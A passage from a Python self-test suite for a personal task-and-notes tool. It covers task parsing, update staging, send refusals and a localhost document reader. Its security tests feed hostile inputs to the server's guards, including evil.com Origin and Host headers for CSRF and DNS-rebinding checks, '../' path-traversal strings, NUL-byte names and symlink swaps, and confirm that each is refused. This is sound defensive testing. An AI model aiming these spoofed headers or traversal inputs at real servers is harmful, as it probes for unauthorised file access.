    ap = inspect.getsource(serve._route(serve._POST_ROUTES, "/api/update/apply"))
    check("update: Apply takes her Touch ID and refuses without the helper",
          'TID.confirm(' in ap and "is not True" in ap
          and 'TID.built("brainconfirm")' in ap
          and ap.index("TID.confirm(") < ap.index("UP.apply("))
    check("update: Apply and the installer are on the alarm's watch list",
          "post_update_apply" in SN.REGIONS["brain/tools/serve.py"]
          and "brain/tools/update.py" in SN.FILES)
    # The review's fixes (21 Dec). Her touch can take minutes: the package
    # is hashed again after it, right before anything is copied.
    after = ap[ap.index("TID.confirm("):]
    check("update: the plan and its hash are checked again after her touch",
          "UP.plan(" in after and "UP.digest(" in after
          and after.index("UP.digest(") < after.index("UP.apply("))
    check("update: the Touch ID prompt names the safety changes it approves",
          "safety change" in ap)
    # Dot paths are the machine's own state, never code; the helpers refuse.
    for rel, want in ((".gitignore", False), (".claude/commands/brief.md", False),
                      (".claude/settings.json", False),
                      ("brain/tools/share-templates/.claude/commands/x.md", False),
                      ("brain/tools/.run-policy/security-seen.json", True),
                      ("brain/tools/.bin/brainconfirm", True),
                      ("brain/.old-chats/a.json", True), ("brain/.cache/x", True),
                      (".claude/settings.local.json", True),
                      (".claude/commands/.hidden/x.md", True),
                      ("brain/tools/x.py", False)):
        check(f"update: {rel} is {'kept as theirs' if want else 'code'}",
              UP.is_data(rel) == want)
    with tempfile.TemporaryDirectory() as td:
        src = os.path.join(td, "pkg")
        os.makedirs(os.path.join(src, "brain", "tools", ".bin"))
        _write(os.path.join(src, "brain", "tools", ".bin"), "brainconfirm", "x")
        check("update: a package carrying the Touch ID helpers is refused",
              _raises(lambda: UP.code_files(src)))
        # Staged where no run may write, cleared with its expiry and on start.
        tgt = os.path.join(td, "mine")
        os.makedirs(os.path.join(tgt, "brain", "tools"))
        _write(os.path.join(tgt, "brain"), "config.json", "{}")
        blob = zip_of(brain)
        p = UP.stage(blob, tgt)
        root = UP.stage_root(tgt)
        check("update: the upload is staged under brain/tools/.run-policy/",
              os.path.realpath(p["dir"]).startswith(os.path.realpath(root) + os.sep)
              and "/brain/tools/.run-policy/" in root.replace(os.sep, "/"))
        sv_keep = dict(serve._update)
        serve._update.clear()
        try:
            serve._update.update(p, token="t1", at=0)
            serve._update_expire("other")
            kept = os.path.isdir(p["dir"]) and serve._update.get("token") == "t1"
            serve._update_expire("t1")
            check("update: the hour's expiry clears that upload and its folder, "
                  "never another", kept and not serve._update
                  and not os.path.exists(p["dir"]))
        finally:
            serve._update.clear()
            serve._update.update(sv_keep)
        UP.stage(blob, tgt)
        UP.clear_stage(tgt)
        check("update: the server's start clears what was left staged",
              not os.path.exists(root))
    view = serve._update_view({"changed": [], "new": [], "same": 0,
                               "watched": [{"file": "f", "what": "w"}] * 55})
    check("update: the preview sends forty safety lines and the whole count",
          len(view["watched"]) == 40 and view["watched_n"] == 55)
    main_src = inspect.getsource(serve.main)
    check("update: the server's start clears staged uploads",
          "clear_stage(" in main_src)


def _review_c_checks():
    """The rest of the 21 Dec review of Batch C."""
    import ast
    from datetime import datetime
    import inspect
    import reset as RS
    import sentinel as SN
    import serve
    import telegram_bridge as TG
    # A second definition silently wins: none left in the tools.
    twice = []
    for fn in sorted(os.listdir(HERE)):
        if not fn.endswith(".py"):
            continue
        try:
            with open(os.path.join(HERE, fn), encoding="utf-8") as f:
                tree = ast.parse(f.read())
        except (OSError, SyntaxError):
            continue
        seen = set()
        for node in tree.body:
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                if node.name in seen:
                    twice.append(f"{fn}:{node.name}")
                seen.add(node.name)
    check("tools: no function is defined twice in one file", not twice,
          ", ".join(twice[:8]))
    # The sweep holding the edit lock gets a minute, not fifteen.
    src = inspect.getsource(serve._sweeps_run)
    check("sweeps: the one holding the edit lock times out in a minute",
          "60 if hold else" in src)
    # The alarm watches scheduling and the administrator wake.
    lab = SN.FILES["brain/tools/autoruns.py"]
    check("alarm: autoruns, its Schedule it and its wake are watched, with a why",
          all(k in SN.REGIONS["brain/tools/serve.py"]
              for k in ("post_autorun_schedule", "post_autorun_wake"))
          and SN.REGIONS["brain/tools/serve.py"]["post_autorun_wake"] == lab
          and "administrator" in SN.WHY.get(lab, ""))
    check("reset: the habits wipe takes the retired habits too",
          "habits-retired.md" in RS.SECTIONS["habits"][0])
    # Telegram never sends a newcomer: four buttons would cut her circles.
    import questions as Q
    ents = [{"open": True, "key": "n1", "kind": "newcomer", "options": ["A"],
             "front": "", "rank": "house", "asked": "2026-01-01"},
            {"open": True, "key": "f1", "kind": "free", "options": [],
             "front": "", "rank": "house", "asked": "2026-01-02"}]
    keep = (Q.entries, TG._qload)
    Q.entries = lambda *a, **k: ents
    TG._qload = lambda: {"sent": {}, "msgs": {}}
    try:
        got = TG._pick_question(datetime.now())
    finally:
        Q.entries, TG._qload = keep
    check("telegram: a newcomer question is never the one sent",
          got is not None and got["key"] == "f1", repr(got))


def run():
    # ── 1. every tool module imports ─────────────────────────────────────
    for m in ("model", "md", "serve", "beeper", "email_send", "email_read",
              "usage", "graph", "sync", "sessions", "recall_hook", "recall",
              "share", "night_config", "people_update", "person_add",
              "llm", "private_gate", "keychain", "run_policy",
              "voice", "hear", "orb", "plan_usage", "pen", "find", "docs"):
        try:
            importlib.import_module(m)
            check(f"import {m}", True)
        except Exception as exc:
            check(f"import {m}", False, str(exc)[:100])

    import md as MD
    import model as M

    # ── 2. parser regressions (temp file, never the live data) ───────────
    today = date(2026, 8, 19)
    ws = (
        "## Test WS\n"
        "- **Status:** Moving\n"
        "- **Ball:** Nobody — nothing owed\n"
        "- **Since:** 2026-07-01\n"
        "- [ ] parked (waiting until 2099-01-01) ~30m\n"
        "- [ ] gone (dropped 2026-08-01) ~15m\n"
        "- [ ] window (due mid—September)\n"
        "- [ ] long ~1h30m\n"
    )
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "ws.md")
        with open(p, "w", encoding="utf-8") as f:
            f.write(ws)
        w = M.load(path=p, today=today)[0]
        t = {x["text"]: x for x in w["tasks"]}
        check("suffix order: (waiting until) survives a trailing ~est",
              t.get("parked", {}).get("until") == "2099-01-01")
        check("suffix order: (dropped) survives a trailing ~est",
              bool(t.get("gone", {}).get("dropped")))

        # The weekly hour: a task more than BATCH_ESCAPE_DAYS late brings its
        # front out of the batch; a task only a few days late does not.
        def _front(name, *tasks):
            return (f"## {name}\n- **Status:** Moving\n"
                    "- **Ball:** Nobody — nothing owed\n- **Since:** 2026-07-01\n"
                    "- **Touched:** 2026-08-18\n" + "".join(f"- [ ] {x}\n" for x in tasks) + "\n")
        bp = os.path.join(td, "batch.md")
        with open(bp, "w", encoding="utf-8") as f:
            f.write(_front("Late front", "Ring the landlord (due 2026-07-30)",
                           "Order the form (due 2026-08-16)")
                    + _front("Recent front", "Order the form (due 2026-08-16)"))
        bcfg = {"now": {"batch": {"day": "fri",
                                  "workstreams": ["Late front", "Recent front"]}}}
        bi = {x["name"]: x for x in M.load(path=bp, cfg=bcfg, today=today)}
        check("weekly hour: a task 20 days late brings its front out of the batch",
              M.BATCH_ESCAPE_DAYS == 14 and not bi["Late front"]["batched"])
        check("weekly hour: a task 3 days late leaves its front batched",
              bi["Recent front"]["batched"])

        with open(bp, "w", encoding="utf-8") as f:
            f.write(_front("Class front", "Hand in the essay (class) (due 2026-07-30)"))
        bcfg2 = {"now": {"batch": {"day": "fri", "workstreams": ["Class front"]}}}
        ci = {x["name"]: x for x in M.load(path=bp, cfg=bcfg2, today=today)}
        check("weekly hour: an expired task 20 days late does not hold its front out",
              ci["Class front"]["tasks"][0]["expired"] and ci["Class front"]["batched"])

        # The sweep lets an event go the day after its date, anything else
        # only after EVENT_DAYS / LATE_DAYS.
        import sweep as SW
        _t = {"done": False, "due_days": -1, "expired": False, "overdue": True}
        check("sweep: a task in Upcoming events is let go the day after its date",
              bool(SW._why_clear(_t, "Upcoming events")))
        for _txt, _want in (("Robin's wedding: 19 October (Lisbon)", True),
                            ("Fly to Mexico for ten days", True),
                            ("Book the hotel for the wedding", False),
                            ("rsvp to Frankie", False)):
            check(f"sweep: events rule on '{_txt[:20]}'",
                  bool(SW._why_clear(dict(_t, text=_txt), "Upcoming events")) is _want)
        check("sweep: the same task elsewhere is kept",
              SW._why_clear(_t, "Lumen") == "")
        check("sweep: an event dated today is kept",
              SW._why_clear(dict(_t, due_days=0, overdue=False),
                            "Upcoming events") == "")
        check("dropped tasks excluded from open count", w["open_tasks"] == 2,
              f"got {w['open_tasks']}")
        check("em-dash fuzzy due parses", t.get("window", {}).get("due") == "2026-09-20",
              str(t.get("window", {}).get("due")))
        check("~1h30m estimate", t.get("long", {}).get("est") == 90,
              str(t.get("long", {}).get("est")))
        check("Ball 'Nobody — reason' is nobody, not them",
              w["ball"] == "nobody" and not w["chase"])
    check("weekend on a Sunday is this weekend",
          M.parse_due("this weekend", today=date(2026, 8, 23))["start"]
          == date(2026, 8, 22))
    check("fuzzy window resolves to its END",
          M.parse_due("end of October", today=today)["end"] == date(2026, 10, 31))

    # ── 2b. the 8 Oct audit's ranking fixes ──────────────────────────────
    check("a lead verb counts only in a task's opening words",
          M.lead_time("Find out who prepares the tax filing") == (0, False)
          and M.lead_time("Ask for two intros, and come prepared") == (0, False))
    check("booking an appointment is still needed after its date",
          M.lead_time("Book or chase the follow-up") == (7, False))
    check("booking travel dies with its date, plurals too",
          M.lead_time("Book flights to Rome") == (14, True))
    check("a recording's '— confirm' marker is not an RSVP",
          M.lead_time("Compare the models (from the recording — confirm)")
          == (0, False))
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "ws.md")
        with open(p, "w", encoding="utf-8") as f:
            f.write("## Events\n- **Status:** Moving\n- **Ball:** Me\n"
                    "- [ ] Full day at the studio — Wednesday (due 2026-10-07)\n"
                    "- [ ] Send the report (due 2026-10-07)\n")
        t = {x["text"]: x for x in
             M.load(path=p, today=date(2026, 10, 8))[0]["tasks"]}
        check("a task naming its own day is an event, asked about once past",
              t["Full day at the studio — Wednesday"]["expired"]
              and not t["Send the report"]["expired"])
    qs = M.asks()
    check("the page asks at most three (plus a pile she opened), each guess "
          "one of its answers",
          len([q for q in qs if not q.get("review")]) <= 3
          and all(q["guess"] in [""] + [a for a, _ in q["buttons"]]
                  for q in qs))
    d10 = date(2026, 10, 10)
    check("prep for a named day that has gone stops counting as late",
          M.event_passed("Get it ready for its 8 Oct gate", d10)
          and M.event_passed("Fill the 8 Oct gate's twelve", d10)
          and not M.event_passed("Send the mentor the 8 Oct gate results", d10)
          and not M.event_passed("Get it ready for its 29 Oct gate", d10)
          and not M.event_passed("Revise for the 3 Jan exam", d10))
    with tempfile.TemporaryDirectory() as td:
        p = os.path.join(td, "ws.md")
        with open(p, "w", encoding="utf-8") as f:
            f.write("## Pile\n- **Status:** Moving\n- **Ball:** Me\n"
                    "- [ ] Write the claims (due 2026-10-01)\n"
                    "- [ ] Sign the agreement (due 2026-10-02)\n"
                    "- [ ] Draft the budget (due 2026-10-03)\n"
                    "- [ ] Get ready for the 8 Oct gate (due 2026-10-08)\n")
        its = M.load(path=p, today=d10)
        pq = [q for q in M.asks(its, {"asked": {}}, today=d10, limit=9)
              if q["ws"] == "Pile"]
        check("three late tasks on one front are one question, not three",
              len(pq) == 1 and pq[0]["kind"] == "pile"
              and len(pq[0]["keys"]) == 3)

    # ── 2c. the find box (8 Oct): a name before a field before the prose ─
    import find as FD
    friend = FD._item("person", "Odile", {"person": "Odile"}, tags=["Porto"])
    other = FD._item("person", "Tarragona", {"person": "Tarragona"},
                     tags=["Porto"], body="Met Odile once")
    cls = FD._item("school", "Pottery for Founders", {"file": "0"},
                   tags=["Teacher: Blair Quennell"])
    sc = lambda it, q: (FD.score(it, FD.words(q), q) or (0,))[0]  # noqa: E731
    check("find: the person named outranks one whose notes name them",
          sc(friend, "odile") > sc(other, "odile") > 0)
    check("find: a half-typed name already finds them", sc(friend, "odi") > 0)
    check("find: a teacher named only in a class file is found",
          sc(cls, "quennell") > 0 and sc(cls, "blair quen") > 0)
    check("find: a word inside another word in prose is not a hit",
          FD.level("odile", "the rodileo report", inside=False)[0] == 0)
    check("find: accents fold one letter for one",
          FD.fold("Élise Großé") == "elise große")

    # ── 3. the two parsers strip identically (the tick-hash contract) ────
    for line in ("Call X ~30m", "Pay Y (due 2026-09-01)",
                 "Z (waiting until 2026-09-01) ~1h30m", "W (urgent) (carrying 2026-08-01)",
                 "Dinner (with: Ana) (when: October) (planned: 2026-10-17) ~2h",
                 "Games night (repeat: monthly) (did: 2026-09-18 2026-10-16)"):
        check(f"taskkey stable for {line!r}",
              MD.taskkey(MD.bare(line)) == MD.taskkey(MD.bare(MD.bare(line))))
    # The season suffixes are state: moving a chip must not move the hash,
    # and a (when …) the brain cannot read must keep its words.
    check("bare strips season suffixes",
          MD.bare("Dinner (with: Ana) (planned: 2026-10-17)") == "Dinner")
    check("unreadable (when …) keeps its words",
          MD.bare("x (when: pigs fly)") == "x (when: pigs fly)")
    check("model and md agree on UNTIL", M.UNTIL.pattern == MD.UNTIL.pattern)
    check("model and md agree on DROPPED", M.DROPPED.pattern == MD.DROPPED.pattern)

    # ── 4. the send boundary refuses (before any network is touched) ─────
    import beeper
    import email_send
    os.environ["LIFEBRAIN_UNATTENDED"] = "1"
    try:
        ok, _ = beeper.send_message("Anyone", "x")
        check("beeper refuses unattended", not ok)
        ok, _ = email_send.send("a@b.c", "s", "b")
        check("email refuses unattended", not ok)
    finally:
        os.environ.pop("LIFEBRAIN_UNATTENDED", None)
    ok, msg = email_send.send("a@b.c", "s", "b", person="Nobody Selftest Xyz")
    check("email refuses an untracked person", not ok and "not on your people" in msg)
    ok, _ = beeper.send_message("Nobody Selftest Xyz", "x")
    check("beeper refuses an untracked person", not ok)

    # ── 4b. the localhost server's origin guard ──────────────────────────
    import serve
    allowed = {"127.0.0.1", "localhost", "::1"}
    check("guard allows the owner's own page",
          serve.request_is_own("127.0.0.1:7718", "http://127.0.0.1:7718", allowed))
    check("guard allows same-origin nav (no Origin)",
          serve.request_is_own("127.0.0.1:7718", None, allowed))
    check("guard blocks a cross-site POST (CSRF)",
          not serve.request_is_own("127.0.0.1:7718", "https://evil.com", allowed))
    check("guard blocks DNS rebinding (foreign Host)",
          not serve.request_is_own("evil.com:7718", None, allowed))
    check("guard blocks a suffix-spoofed host",
          not serve.request_is_own("127.0.0.1.evil.com", None, allowed))
    origins = {"127.0.0.1:7718", "localhost:7718"}
    check("guard blocks another localhost port (a dev server's page)",
          not serve.request_is_own("127.0.0.1:7718", "http://localhost:3000",
                                   allowed, origins))
    check("guard allows the page's own port",
          serve.request_is_own("127.0.0.1:7718", "http://127.0.0.1:7718",
                               allowed, origins))
    # The document reader (17 Dec): a file a chat names is found by its
    # conversation and a name, never a bare path, and every check runs again.
    import toshare as _TS
    _ld, _tr = serve.SESS._load, serve.SESS.transcript
    with tempfile.TemporaryDirectory() as _dt, tempfile.TemporaryDirectory() as _out:
        _dt = os.path.realpath(_dt)
        for _n, _b in (("ok.md", "# Hi\n"), ("x-confidential.md", "# No\n"),
                       ("made.docx", "PK"), ("other.docx", "PK")):
            with open(os.path.join(_dt, _n), "w") as _f:
                _f.write(_b)
        with open(os.path.join(_out, "away.md"), "w") as _f:
            _f.write("# Away\n")
        _cv = [{"id": "st-doc", "path": _dt}, {"id": "st-brain", "path": serve.ROOT}]
        serve.SESS._load = lambda: {"convos": _cv}
        serve.SESS.transcript = lambda cid: [{"k": "work", "steps": [
            {"s": "Wrote made.docx", "f": os.path.join(_dt, "made.docx")}]}]
        try:
            _ok = lambda f, o=False: serve.convo_doc("st-doc", f, o)[0] is not None
            check("reader: a .md in the conversation's folder opens", _ok("ok.md"))
            check("reader: a file outside the folder is refused",
                  not _ok(os.path.join(_out, "away.md")))
            check("reader: a .. path out of the folder is refused",
                  not _ok("../" + os.path.basename(_out) + "/away.md"))
            check("reader: a confidential-named file is refused",
                  not _ok("x-confidential.md"))
            check("reader: a non-Markdown file is not read",
                  not _ok("made.docx"))
            check("reader: it opens in its app only a file the chat wrote",
                  _ok("made.docx", True) and not _ok("other.docx", True))
            check("reader: no conversation, no file",
                  serve.convo_doc("nope", "ok.md")[0] is None)
            check("reader: a name with a NUL byte is refused, not a crash",
                  serve.convo_doc("st-doc", "a\x00b.md")[0] is None)
            os.symlink(os.path.join(_out, "away.md"), os.path.join(_dt, "link.md"))
            check("reader: a link out of the folder is refused", not _ok("link.md"))
            # Edit, in a brain of its own: only a document this conversation
            # wrote, in a folder documents live in, and never over a change
            # made since she opened it.
            import docs as _DC
            _keep = (serve.ROOT, serve.BRAIN, _DC.BRAIN, _DC.find)
            with tempfile.TemporaryDirectory() as _tb:
                _tb = os.path.realpath(_tb)
                _tbb = os.path.join(_tb, "brain")
                for _n in ("drafts/d.md", "drafts/e.md", "journal/x.md",
                           "reference/r.md", "workstreams.md"):
                    os.makedirs(os.path.dirname(os.path.join(_tbb, _n)), exist_ok=True)
                    with open(os.path.join(_tbb, _n), "w") as _f:
                        _f.write("# One\n")
                _cv.append({"id": "st-tb", "path": _tb})
                serve.ROOT, serve.BRAIN, _DC.BRAIN = _tb, _tbb, _tbb
                _DC.find = lambda fid, pf=None: None        # off the Files list
                _wrote = lambda *names, **kw: (lambda cid: [{"k": "work", "steps": [
                    dict({"s": "Wrote " + os.path.basename(n),
                          "f": os.path.join(_tbb, n)}, **kw) for n in names]}])
                _ed = lambda f: (serve.convo_doc("st-tb", f)[0] or {}).get("editable")
                _was = serve.SESS.transcript
                try:
                    serve.SESS.transcript = _wrote()
                    check("reader: the journal is never read",
                          serve.never_serve(os.path.join(_tbb, "journal", "x.md"))
                          and serve.convo_doc("st-tb", "brain/journal/x.md")[0] is None
                          and serve.convo_doc("st-tb", "brain/drafts/d.md")[0] is not None)
                    check("reader: a brain file the chat only links to is read-only",
                          _ed("drafts/d.md") is False)
                    serve.SESS.transcript = _wrote("drafts/d.md", "workstreams.md",
                                                   "reference/r.md")
                    check("reader: a draft the chat wrote can be edited",
                          _ed("drafts/d.md") is True and _ed("drafts/e.md") is False)
                    check("reader: the Plate and the reference stay read-only, written or not",
                          _ed("workstreams.md") is False and _ed("reference/r.md") is False)
                    _e = serve.convo_doc("st-tb", "drafts/d.md")[0]
                    _st = _DC.stamp(_e["path"])
                    check("reader: what it reads carries a stamp",
                          bool(_st) and _DC.read(_e).get("stamp") == _st)
                    with open(_e["path"], "w") as _f:
                        _f.write("# A run changed this, longer\n")
                    try:
                        _DC.save(_e, "# Hers\n", _st)
                        check("reader: an edit never lands over a newer change", False)
                    except ValueError:
                        with open(_e["path"]) as _f:
                            check("reader: an edit never lands over a newer change",
                                  "A run changed" in _f.read())
                    _DC.save(_e, "# Hers\n", _DC.stamp(_e["path"]))
                    with open(_e["path"]) as _f:
                        check("reader: an edit on the file as she read it saves",
                              _f.read() == "# Hers\n"
                              and not [x for x in os.listdir(os.path.dirname(_e["path"]))
                                       if x.startswith(".save-")])
                    serve.SESS.transcript = _wrote("drafts/d.md", bad=True)
                    check("reader: a write that failed unlocks nothing",
                          _ed("drafts/d.md") is False)
                finally:
                    serve.SESS.transcript = _was
                    serve.ROOT, serve.BRAIN, _DC.BRAIN, _DC.find = _keep
                    _cv.pop()
            _was = serve.SESS.transcript
            serve.SESS.transcript = lambda cid: [{"k": "work", "steps": [
                {"s": "Wrote ok.md", "f": os.path.join(_dt, "ok.md")}]}]
            _e = serve.convo_doc("st-doc", "ok.md")[0]
            check("reader: a file outside the brain is never edited here",
                  _e is not None and not _e["editable"])
            serve.SESS.transcript = _was
            try:
                serve._doc_for({"id": "st-doc", "file": os.path.join(_out, "away.md")})
                check("reader: a request naming an outside file raises", False)
            except ValueError:
                check("reader: a request naming an outside file raises", True)
        finally:
            serve.SESS._load, serve.SESS.transcript = _ld, _tr
        # The raw routes (20 Dec): the bytes of a page, PDF or picture a
        # conversation made, for the reader's frame, under a policy that
        # takes the page's rights away. And the static half: a page no
        # builder wrote goes out the same way, whatever folder it sits in.
        import docs as _DC
        import io as _io
        _keep = (serve.ROOT, serve.BRAIN, _DC.BRAIN, _DC.find)
        with tempfile.TemporaryDirectory() as _rt, tempfile.TemporaryDirectory() as _ro:
            _rt, _ro = os.path.realpath(_rt), os.path.realpath(_ro)
            _rb = os.path.join(_rt, "brain")
            _mk = {"files/page.html": "<p>hi</p>", "files/other.html": "<p>x</p>",
                   "files/pic.png": "\x89PNG", "files/pic.svg": "<svg/>",
                   "files/doc.pdf": "%PDF-1.4", "files/data.csv": "a,b",
                   "files/notes.md": "# N\n", "files/x-confidential.html": "<p/>",
                   "files/run.sh": "echo", "files/big.html": "x" * ((2 << 20) + 1),
                   "files/api/x.html": "<p/>", "journal/j.md": "# J\n",
                   "index.html": "<p>page</p>", "parts/p.html": "<p/>",
                   "parts/x.html": "<p/>", "drafts/notmine.csv": "a,b",
                   "drafts/mine.csv": "a,b", "files/other.md": "# O\n",
                   "files/mine.md": "# M\n",
                   "school/guides/c/_course.html": "<p/>",
                   "school/guides/c/deeper/x.html": "<p/>",
                   "school/sheet.html": "<p/>", "drafts/d.svg": "<svg/>",
                   "school/brain-test-drive.html": "<p/>",
                   "school/new-page.html": "<p/>", "files/real.csv": "a,b",
                   "files/hsrc.html": "<p/>", "sessions/s.md": "# S\n",
                   "sessions/s.html": "<p/>",
                   "drafts/d.xml": "<x/>", "files/d/index.html": "<p/>"}
            for _n, _b in _mk.items():
                os.makedirs(os.path.dirname(os.path.join(_rb, _n)), exist_ok=True)
                with open(os.path.join(_rb, _n), "w", encoding="latin-1") as _f:
                    _f.write(_b)
            with open(os.path.join(_ro, "away.html"), "w") as _f:
                _f.write("<p>away</p>")
            os.symlink(os.path.join(_ro, "away.html"), os.path.join(_rb, "files", "link.html"))
            os.symlink(os.path.join(_rb, "files", "page.html"),
                       os.path.join(_rb, "index2.html"))
            # A step wrote swap.csv; Bash later swapped it for a link to a
            # file the chat never wrote. A folder link reaches a written page.
            os.symlink(os.path.join(_rb, "files", "real.csv"),
                       os.path.join(_rb, "files", "swap.csv"))
            os.symlink(os.path.join(_rb, "files"), os.path.join(_rb, "linkdir"))
            # The same swap in drafts/, for the reader's open and edit, and
            # the conversation folder under a second spelling (/tmp is
            # /private/tmp on a Mac).
            os.symlink(os.path.join(_rb, "drafts", "notmine.csv"),
                       os.path.join(_rb, "drafts", "sym.csv"))
            os.symlink(os.path.join(_rb, "files", "other.md"),
                       os.path.join(_rb, "files", "symd.md"))
            _alias = os.path.join(_ro, "alias")
            os.symlink(_rt, _alias)
            os.link(os.path.join(_rb, "files", "hsrc.html"),
                    os.path.join(_rb, "files", "hl.html"))
            _wrote = [os.path.join(_rb, "files", n) for n in (
                "page.html", "pic.png", "pic.svg", "doc.pdf", "data.csv",
                "x-confidential.html", "run.sh", "big.html", "link.html",
                "swap.csv", "hsrc.html", "hl.html")] \
                + [os.path.join(_rb, "sessions", "s.html")] \
                + [os.path.join(_rb, "drafts", n) for n in ("sym.csv", "mine.csv")] \
                + [os.path.join(_rb, "files", n) for n in ("symd.md", "mine.md")]
            serve.ROOT, serve.BRAIN, _DC.BRAIN = _rt, _rb, _rb
            serve.SESS._load = lambda: {"convos": [{"id": "st-raw", "path": _rt}]}
            serve.SESS.transcript = lambda cid: [{"k": "work", "steps": [
                {"s": "Wrote " + os.path.basename(f), "f": f} for f in _wrote]}]
            try:
                _rc = lambda f: serve.convo_raw("st-raw", f)[0]
                _rh = lambda f: dict(serve.convo_raw("st-raw", f)[1] or [])
                check("raw: a page the chat wrote is served", _rc("brain/files/page.html") == 200
                      and _rc("files/page.html") == 200)
                check("raw: a file outside the folder is refused",
                      _rc(os.path.join(_ro, "away.html")) == 404)
                check("raw: any .. is refused, even one that stays inside",
                      _rc("brain/files/../../" + os.path.basename(_ro) + "/away.html") == 404
                      and _rc("brain/files/../files/page.html") == 404)
                check("raw: a link out of the folder is refused, written or not",
                      _rc("brain/files/link.html") == 404)
                check("raw: the journal is never served", _rc("brain/journal/j.md") == 404)
                check("raw: a confidential-named file is refused, written or not",
                      _rc("brain/files/x-confidential.html") == 404)
                check("raw: a name with a NUL byte is refused, not a crash",
                      _rc("brain/files/a\x00b.html") == 404)
                check("raw: a page the chat did not write is refused, Markdown is not",
                      _rc("brain/files/other.html") == 404
                      and _rc("brain/files/notes.md") == 200)
                check("raw: a kind the reader does not show is 415",
                      _rc("brain/files/run.sh") == 415)
                check("raw: a page over 2 MB is 413", _rc("brain/files/big.html") == 413)
                check("raw: no conversation, no file",
                      serve.convo_raw("nope", "brain/files/page.html")[0] == 404
                      and _rc("") == 404)
                _h = _rh("brain/files/page.html")
                check("raw: a page is sandboxed with no script, no network, no same-origin",
                      _h.get("Content-Type") == "text/html; charset=utf-8"
                      and _h.get("Content-Security-Policy") == serve.CSP_DOC
                      and serve.CSP_DOC.startswith("sandbox;")
                      and "allow-" not in serve.CSP_DOC
                      and "script-src 'none'" in serve.CSP_DOC
                      and "unsafe-inline" not in serve.CSP_DOC.split("script-src")[1].split(";")[0]
                      and all(d in serve.CSP_DOC for d in (
                          "default-src 'none'", "connect-src 'none'",
                          "form-action 'none'", "frame-src 'none'")))
                check("raw: no other site may frame any kind",
                      all("frame-ancestors 'self'" in c for c in (
                          serve.CSP_DOC, serve.CSP_SVG, serve.CSP_PDF, serve.CSP_IMAGE,
                          serve.CSP_TEXT, serve.CSP_ERROR))
                      and all("frame-ancestors 'self'" in _rh("brain/files/" + n).get(
                          "Content-Security-Policy", "") for n in (
                          "page.html", "pic.png", "pic.svg", "doc.pdf", "data.csv",
                          "notes.md")))
                check("raw: a link swapped in after the write serves neither name",
                      _rc("brain/files/swap.csv") == 404 and _rc("brain/files/real.csv") == 404
                      and not serve._convo_wrote_exact("st-raw", _rt,
                                                       os.path.join(_rb, "files", "real.csv"))
                      and not hasattr(serve, "_convo_wrote"))
                _od = lambda f: serve.convo_doc("st-raw", f, opening=True)[0]
                check("reader: open-in-its-app refuses a link swapped in after the write",
                      _od("brain/drafts/sym.csv") is None
                      and _od("brain/drafts/notmine.csv") is None
                      and _od("brain/drafts/mine.csv") is not None)
                _ed = lambda f: (serve.convo_doc("st-raw", f)[0] or {}).get("editable")
                check("reader: a link swapped in after the write is not editable",
                      _ed("brain/files/symd.md") is False
                      and _ed("brain/files/other.md") is False
                      and _ed("brain/files/mine.md") is True)
                check("raw: the conversation folder under another spelling still serves",
                      _rc(os.path.join(_alias, "brain", "files", "page.html")) == 200
                      and _rc(os.path.join(_alias, "brain", "linkdir", "page.html")) == 404
                      and _rc(os.path.join(_alias, "brain", "files", "swap.csv")) == 404
                      and serve._real_spelling(_rt, os.path.join(_alias, "brain", "x"))
                      == os.path.join(_rb, "x"))
                check("raw: a written page reached through a folder link is refused",
                      _rc("brain/linkdir/page.html") == 404)
                check("raw: a hard-linked file is refused under both names",
                      _rc("brain/files/hl.html") == 404 and _rc("brain/files/hsrc.html") == 404
                      and _rc("brain/files/page.html") == 200)
                check("raw and reader: nothing under sessions/ is served",
                      _rc("brain/sessions/s.md") == 404 and _rc("brain/sessions/s.html") == 404
                      and serve.convo_doc("st-raw", "brain/sessions/s.md")[0] is None
                      and serve.convo_doc("st-raw", "brain/files/notes.md")[0] is not None)
                check("raw: every kind is nosniff, no-referrer",
                      all(_rh("brain/files/" + n).get("X-Content-Type-Options") == "nosniff"
                          and _rh("brain/files/" + n).get("Referrer-Policy") == "no-referrer"
                          for n in ("page.html", "pic.png", "pic.svg", "doc.pdf",
                                    "data.csv", "notes.md")))
                _h = _rh("brain/files/pic.svg")
                check("raw: an svg is a sandboxed image",
                      _h.get("Content-Type") == "image/svg+xml"
                      and _h.get("Content-Security-Policy", "").startswith("sandbox;"))
                _h = _rh("brain/files/doc.pdf")
                check("raw: a PDF is a PDF, inline, with every fetch shut",
                      _h.get("Content-Type") == "application/pdf"
                      and _h.get("Content-Disposition") == "inline"
                      and "default-src 'none'" in _h.get("Content-Security-Policy", ""))
                check("raw: a picture keeps its type, text is plain text",
                      _rh("brain/files/pic.png").get("Content-Type") == "image/png"
                      and _rh("brain/files/data.csv").get("Content-Type")
                      == "text/plain; charset=utf-8"
                      and _rh("brain/files/notes.md").get("Content-Type")
                      == "text/plain; charset=utf-8")
                # The Files list's route: only an id from a fresh list.
                _ids = {"aaaaaaaaaaaaaaaa": "files/page.html",
                        "bbbbbbbbbbbbbbbb": "files/x-confidential.html",
                        "cccccccccccccccc": "journal/j.md",
                        "dddddddddddddddd": "files/run.sh"}
                _DC.find = lambda fid, pf=None: ({"path": os.path.join(_rb, _ids[fid])}
                                                 if fid in _ids else None)
                check("raw files: an id in the list is served sandboxed",
                      serve.files_raw("aaaaaaaaaaaaaaaa")[0] == 200
                      and dict(serve.files_raw("aaaaaaaaaaaaaaaa")[1]).get(
                          "Content-Security-Policy") == serve.CSP_DOC)
                check("raw files: an id not in the list, or a path, is refused",
                      serve.files_raw("eeeeeeeeeeeeeeee")[0] == 404
                      and serve.files_raw(os.path.join(_rb, "files", "page.html"))[0] == 404)
                check("raw files: confidential and journal entries are refused",
                      serve.files_raw("bbbbbbbbbbbbbbbb")[0] == 404
                      and serve.files_raw("cccccccccccccccc")[0] == 404)
                check("raw files: a kind not shown is 415",
                      serve.files_raw("dddddddddddddddd")[0] == 415)

                # Through the handler, as a browser asks.
                def _http(path, origin=None):
                    h = serve.Handler.__new__(serve.Handler)
                    h.path, h.command, h.request_version = path, "GET", "HTTP/1.0"
                    h.requestline, h.client_address = "GET " + path, ("127.0.0.1", 0)
                    h.headers = {"Host": "127.0.0.1:7718"}
                    if origin:
                        h.headers["Origin"] = origin
                    h.directory, h.wfile = _rb, _io.BytesIO()
                    h.close_connection = True
